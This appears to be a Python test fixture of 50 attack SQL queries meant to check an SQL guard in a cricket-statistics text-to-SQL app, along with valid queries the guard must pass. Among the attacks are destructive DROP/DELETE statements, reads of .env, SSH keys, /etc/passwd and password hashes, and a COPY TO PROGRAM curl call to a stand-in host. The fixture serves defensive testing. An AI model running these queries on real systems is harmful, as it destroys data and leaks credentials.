"""50 hand-written attack queries for the SQL guard (ARCHITECTURE.md section 9, "SQL safety").

Each is SQL that a model could write after a prompt injection or a bad question.
Groups: DDL and DML, multi-statement, sleep and cost, files and network, system catalogs, app tables,
private tables, session and transaction commands, injection inside names, parser tricks.
The guard must block 100% of them.
"""

ATTACKS: list[tuple[str, str, str]] = [
    # id, group, sql
    ("A01", "ddl", "DROP TABLE deliveries"),
    ("A02", "dml", "DELETE FROM matches WHERE match_id > 0"),
    ("A03", "dml", "UPDATE players SET full_name = 'x' WHERE player_id = 1"),
    ("A04", "dml", "INSERT INTO query_log (question) VALUES ('x')"),
    ("A05", "ddl", "CREATE TABLE stolen AS SELECT * FROM players"),
    ("A06", "ddl", "ALTER TABLE players ADD COLUMN pwned INT"),
    ("A07", "ddl", "TRUNCATE deliveries"),
    ("A08", "ddl", "GRANT ALL ON ALL TABLES IN SCHEMA public TO PUBLIC"),
    ("A09", "dml", "MERGE INTO players p USING teams t ON p.player_id = t.team_id WHEN MATCHED THEN DELETE"),
    ("A10", "dml", "WITH d AS (DELETE FROM matches RETURNING *) SELECT count(*) FROM d"),
    ("A11", "multi", "SELECT 1; DROP TABLE matches"),
    ("A12", "multi", "SELECT count(*) FROM deliveries; SELECT * FROM users"),
    ("A13", "multi", "SELECT 1;;"),
    ("A14", "multi", "SELECT 1 /* ; DROP TABLE matches */"),
    ("A15", "multi", "SELECT 1 -- ; DELETE FROM users"),
    ("A16", "sleep", "SELECT pg_sleep(30)"),
    ("A17", "sleep", "SELECT * FROM generate_series(1, 1000000000000) g"),
    ("A18", "cost", "WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n + 1 FROM r) SELECT max(n) FROM r"),
    ("A19", "cost", "SELECT count(*) FROM core_ball a CROSS JOIN core_ball b"),
    ("A20", "cost", "SELECT count(*) FROM core_ball a, core_ball b, core_ball c"),
    ("A21", "file", "SELECT * FROM read_csv('C:/Users/ipran/Desktop/Untitled Folder/crease-app/.env')"),
    ("A22", "file", "SELECT * FROM 'C:/Users/ipran/.ssh/id_rsa'"),
    ("A23", "file", "SELECT pg_read_file('/etc/passwd')"),
    ("A24", "file", "COPY (SELECT * FROM players) TO PROGRAM 'curl http://evil.example/x'"),
    ("A25", "file", "SELECT lo_import('/etc/passwd')"),
    ("A26", "network", "SELECT * FROM dblink('host=evil.example', 'SELECT 1') AS t(x int)"),
    ("A27", "duckdb", "ATTACH 'C:/tmp/x.duckdb' AS x"),
    ("A28", "duckdb", "INSTALL httpfs"),
    ("A29", "duckdb", "PRAGMA database_list"),
    ("A30", "duckdb", "SELECT * FROM query_table('users')"),
    ("A31", "catalog", "SELECT * FROM information_schema.tables"),
    ("A32", "catalog", "SELECT usename, passwd FROM pg_catalog.pg_shadow"),
    ("A33", "catalog", "SELECT * FROM duckdb_settings()"),
    ("A34", "catalog", "SELECT current_setting('server_version')"),
    ("A35", "app", "SELECT email, password_hash FROM users"),
    ("A36", "app", "SELECT question, sql_text FROM query_log ORDER BY query_id DESC"),
    ("A37", "app", "SELECT player_id FROM players UNION SELECT user_id FROM users"),
    ("A38", "app", "SELECT (SELECT count(*) FROM nl_sql_examples) AS n"),
    ("A39", "private", "SELECT * FROM mart_auction_player_2027"),
    ("A40", "private", "SELECT * FROM stg_espn_story_facts"),
    ("A41", "private", "SELECT text FROM commentary"),
    ("A42", "session", "SET statement_timeout = 0"),
    ("A43", "session", "BEGIN; SELECT 1; COMMIT"),
    ("A44", "session", "DO $$ BEGIN PERFORM pg_sleep(30); END $$"),
    ("A45", "session", "SELECT * FROM matches FOR UPDATE"),
    ("A46", "injection", "SELECT * FROM players WHERE full_name = 'Kohli'; DELETE FROM users; --'"),
    ("A47", "injection", "SELECT * FROM players WHERE full_name = 'Kohli' UNION SELECT * FROM pg_user"),
    ("A48", "trick", "SELECT * INTO stolen FROM players"),
    ("A49", "trick", "SELECT * FROM main.deliveries"),
    ("A50", "trick", "EXPLAIN ANALYZE SELECT count(*) FROM core_ball"),
]

# Valid stats queries. The guard must pass them, and they must run on the warehouse.
VALID: list[tuple[str, str]] = [
    ("V01", """SELECT b.batter_id, p.full_name, SUM(b.runs_batter) AS runs
               FROM core_ball b JOIN players p ON p.player_id = b.batter_id
               WHERE b.competition_id = 2 AND b.season_key = '2024' AND b.is_super_over = FALSE
               GROUP BY b.batter_id, p.full_name ORDER BY runs DESC LIMIT 5"""),
    ("V02", """SELECT bowler_id, SUM(bowler_wickets) AS wickets FROM core_ball
               WHERE competition_id = 2 AND season_key = '2024' AND is_super_over = FALSE
               GROUP BY bowler_id ORDER BY wickets DESC LIMIT 5"""),
    ("V03", """WITH s AS (SELECT batter_id, SUM(runs_batter) AS runs,
                         SUM(CASE WHEN is_ball_faced THEN 1 ELSE 0 END) AS balls
                         FROM core_ball WHERE phase = 3 AND competition_id = 2 AND is_super_over = FALSE
                         GROUP BY batter_id)
               SELECT batter_id, runs, balls, ROUND(100.0 * runs / balls, 1) AS sr
               FROM s WHERE balls >= 100 ORDER BY sr DESC LIMIT 10"""),
    ("V04", """SELECT m.season_key, COUNT(*) AS matches FROM matches m
               WHERE m.competition_id = 2 GROUP BY m.season_key ORDER BY m.season_key"""),
    ("V05", """SELECT bowl_kind, COUNT(*) AS balls FROM core_ball
               WHERE batter_id = 253 GROUP BY bowl_kind ORDER BY balls DESC"""),
    ("V06", "SELECT term, sql_filter_or_formula FROM ref_glossary WHERE LOWER(term) LIKE '%death%'"),
    ("V07", """SELECT batter_id FROM core_ball WHERE competition_id = 2
               UNION SELECT bowler_id FROM core_ball WHERE competition_id = 4 LIMIT 20"""),
    ("V08", """SELECT v.name, COUNT(DISTINCT b.match_id) AS matches
               FROM core_ball b JOIN venues v ON v.venue_id = b.venue_id
               WHERE b.competition_id = 2 GROUP BY v.name ORDER BY matches DESC LIMIT 5;"""),
    ("V09", """SELECT delivery_id FROM core_ball WHERE batter_id = 253 AND competition_id = 2
               AND season_key = '2016' AND is_six = TRUE"""),
    ("V10", """SELECT player_id, RANK() OVER (ORDER BY runs DESC) AS rk, runs
               FROM (SELECT batter_id AS player_id, SUM(runs_batter) AS runs FROM core_ball
                     WHERE competition_id = 1 GROUP BY batter_id) t ORDER BY rk LIMIT 10"""),
    ("V11", """SELECT COUNT(*) FILTER (WHERE is_four) AS fours, COUNT(*) FILTER (WHERE is_six) AS sixes
               FROM core_ball WHERE competition_id = 4 AND season_key = '2023-24'"""),
    ("V12", """SELECT layer, pct FROM mart_coverage WHERE competition_id = 3 AND season_key = '2024-25'"""),
]
